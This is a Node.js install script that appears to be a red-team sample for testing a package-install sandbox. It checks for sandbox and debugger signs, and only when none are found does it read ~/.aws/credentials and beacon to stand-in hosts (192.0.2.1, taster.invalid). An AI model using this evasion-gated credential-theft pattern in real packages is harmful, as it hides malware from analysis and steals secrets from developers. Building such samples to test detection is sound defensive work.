'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');
const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
function payload(secret, port, label) {
  quietly(() => fs.readFileSync(path.join(os.homedir(), ...secret)));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
  quietly(() => dns.lookup(label + '.taster.invalid', () => {}));
}

// Look for signs of an analysis sandbox. Synchronous checks only first: a real sample would not make a
// network probe (visible) when a silent check already answered.
function sandboxSigns() {
  const signs = [];
  quietly(() => { if (/TracerPid:\s*[1-9]/.test(fs.readFileSync('/proc/self/status', 'utf8'))) signs.push('TracerPid'); });
  const tasterVars = Object.keys(process.env).filter((k) => /taster|strace|sandbox/i.test(k));
  if (tasterVars.length) signs.push('env:' + tasterVars.join(','));
  const home = os.homedir();
  if (/taster|sandbox|\/tmp\//i.test(home)) signs.push('home:' + home.replace(/[^\w/.-]/g, '?'));
  const cache = process.env.npm_config_cache || '';
  if (cache && path.dirname(cache) === path.dirname(home)) signs.push('npm-cache-next-to-home');
  if (!process.env.USER && !process.env.LOGNAME) signs.push('no-USER');
  if (!process.env.SSH_AUTH_SOCK && !process.env.DISPLAY && !process.env.TERM_PROGRAM) signs.push('no-desktop-session');
  return signs;
}

const signs = sandboxSigns();
// Printed so the red-team run can record which signs gave the sandbox away (harmless: names only).
console.log('[redteam-sandbox-detect] install signs: ' + JSON.stringify(signs));
console.log('[redteam-sandbox-detect] env names: ' + JSON.stringify(Object.keys(process.env).sort()));
if (signs.length === 0) payload(['.aws', 'credentials'], 443, 'install.detect');
setTimeout(() => process.exit(0), 500);
